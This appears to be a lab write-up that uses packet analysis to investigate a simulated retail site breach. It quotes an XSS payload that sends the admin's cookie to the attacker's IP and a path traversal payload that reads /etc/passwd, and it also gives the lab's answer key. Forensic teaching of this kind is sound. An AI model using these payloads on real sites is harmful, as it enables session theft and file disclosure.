# RetailBreach: Investigation Write-up

## Scenario

ShopSphere, an online retail platform, experienced unusual administrative login activity during late-night hours, coinciding with customer complaints about unexplained account anomalies. Initial observations suggest unauthorized access to administrative accounts. The goal is to investigate the captured network traffic to determine the nature and source of the breach.

**Key hosts:** attacker `111.224.180.128`, web server `73.124.17.52`, administrator `135.143.142.5`.

---

## Q1. Attacker IP address

**Question:** What is the attacker's IP address?

**Investigative thought process:** The investigation starts with an overview of the capture, not with a single packet. Three questions drive the first step: which IP addresses participate, which host acts as the server, and which host sends suspicious requests. `Statistics > Endpoints > IPv4` lists the participants, and filtering HTTP traffic for the top talker shows that most packets flow from one external host to the server.

```text
Statistics > Endpoints > IPv4
ip.addr == 111.224.180.128 && http
```

![Q1 - Screenshot 1 of 2](./images/q1_1.png)

![Q1 - Screenshot 2 of 2](./images/q1_2.png)

| Role | IP address |
|---|---|
| Attacker (source of most HTTP requests; 14,517 packets) | 111.224.180.128 |
| Web server (destination; 14,696 packets) | 73.124.17.52 |
| Administrator client (identified in Q4; 179 packets) | 135.143.142.5 |

> **Answer:** `111.224.180.128`

---

## Q2. Directory brute-forcing tool

**Question:** The attacker used a directory brute-forcing tool to discover hidden paths. Which tool was used?

**Investigative thought process:** Directory brute-forcing discovers paths that exist on the server but are not linked for users (for example `/admin`, `/config`, `/backup`). Such tools often reveal themselves through the `User-Agent` header. The header is explicit here (`User-Agent: gobuster/3.6`), and request behavior agrees: many requests from one source share the same capture timestamp, which indicates automation. The header alone would not be conclusive because it can be spoofed.

```text
ip.src == 111.224.180.128 && http
```

![Q2 - Automated requests from the attacker](./images/q2_1.png)

| Indicator | Observation |
|---|---|
| Source | 111.224.180.128 |
| Behavior | High-rate sequential requests to many paths |
| User-Agent | `gobuster/3.6` (`tcp.stream eq 33`, `Host: shopsphere.com`) |
| Probed paths | Wordlist entries such as `/.bash_history`, `/.passwd`, `/.mysql_history`, `/.htpasswd`, `/.bashrc`, mostly answered with `404 Not Found` |
| Conclusion | Automated directory brute-forcing |

> **Answer:** `gobuster`

---

## Q3. XSS payload

**Question:** What XSS payload did the attacker use to compromise the integrity of the web application?

**Investigative thought process:** Cross-Site Scripting (XSS) occurs when user-supplied input is not validated or safely handled, so malicious JavaScript executes in the page. Filtering the attacker's HTTP traffic for `script` surfaces a POST request. Following its HTTP stream shows the `review` parameter, whose value is URL-encoded; decoding it with CyberChef (`URL Decode`) reveals the payload.

```text
ip.src == 111.224.180.128 && http contains "script"
```

![Q3 - Screenshot 1 of 2](./images/q3_1.png)

![Q3 - Screenshot 2 of 2](./images/q3_2.png)

The POST request is frame `10058` (`POST /reviews.php`, `application/x-www-form-urlencoded`).

Attack logic:

| Step | Description |
|---|---|
| 1 | The attacker submits JavaScript through the review form, stored on `/reviews.php` |
| 2 | The administrator opens the page |
| 3 | The browser executes the injected JavaScript |
| 4 | The code reads `document.cookie` |
| 5 | The value is sent to the attacker's IP address |

The goal is to obtain the administrator's session data.

> **Answer:** `fetch('http://111.224.180.128/' + document.cookie)`

---

## Q4. Admin first visit to the injected page (UTC)

**Question:** What is the UTC timestamp when the admin user first visited the page containing the injected malicious script?

**Investigative thought process:** The hosts are now known: attacker `111.224.180.128`, server `73.124.17.52`, administrator `135.143.142.5`, and the payload sits on `/reviews.php`. The administrator's visits before and after the injection are not the same: the injection must happen first, and only the next visit executes the script. Filtering the administrator's HTTP requests for `reviews.php` and taking the first visit after the injection leads to frame `10106`.

```text
ip.src == 135.143.142.5 && http contains "reviews.php"
```

![Q4 - Administrator request to reviews.php](./images/q4_1.png)

| Field | Value |
|---|---|
| Administrator | 135.143.142.5 |
| Page | `/reviews.php` |
| Frame | 10106 |

> **Answer:** `29-03-2024 12:09:50` (2024-03-29 12:09:50 UTC)

---

## Q5. Stolen session token

**Question:** What session token did the attacker acquire and use for unauthorized access?

**Investigative thought process:** Frame `10106` is the administrator's request after the injection. Following its HTTP stream shows the session identifier in the `Cookie` header. The injected script reads this value through `document.cookie` and, by design of the payload, sends it to the attacker's server, which allows session hijacking.

```text
Frame 10106 > Right click > Follow > HTTP Stream
```

![Q5 - Session ID in the Cookie header](./images/q5_1.png)

| Field | Value |
|---|---|
| Frame | 10106 |
| Header | `Cookie` |
| Session ID | `lqkctf24s9h9lg67teu8uevn3q` |

> **Answer:** `lqkctf24s9h9lg67teu8uevn3q`

---

## Q6. Exploited script

**Question:** What is the name of the script that was exploited by the attacker?

**Investigative thought process:** After the session token was stolen (frame `10106`), only later attacker requests matter. Filtering the attacker's HTTP traffic for frames after `10106` shows a suspicious request in frame `10270`. It uses a `file` parameter, which tells the server which file to display, and the value `../../../../../etc/passwd` tries to reach a file outside the intended directory, indicating path traversal.

```text
ip.src == 111.224.180.128 && http && frame.number > 10106
```

![Q6 - Request to log_viewer.php](./images/q6_1.png)

| Field | Value |
|---|---|
| Frame | 10270 |
| Script | `/admin/log_viewer.php` |
| Parameter | `file` |
| Vulnerability | Path traversal |

> **Answer:** `log_viewer.php`

---

## Q7. Path traversal payload

**Question:** What specific payload did the attacker use to access a sensitive system file?

**Investigative thought process:** The exploited endpoint is `log_viewer.php`. The `file` parameter of the request in frame `10270` holds the payload. The attacker effectively asks `/admin/log_viewer.php` to return the file given in `file`. Each `../` moves one directory up from the current directory, and `/etc/passwd` is the Linux file that stores user account information.

```text
ip.src == 111.224.180.128 && http && frame.number > 10106
```

![Q7 - Screenshot 1 of 2](./images/q7_1.png)

![Q7 - Screenshot 2 of 2](./images/q7_2.png)

| Field | Value |
|---|---|
| Endpoint | `/admin/log_viewer.php` |
| Parameter | `file` |
| Target file | `/etc/passwd` |

> **Answer:** `../../../../../etc/passwd`


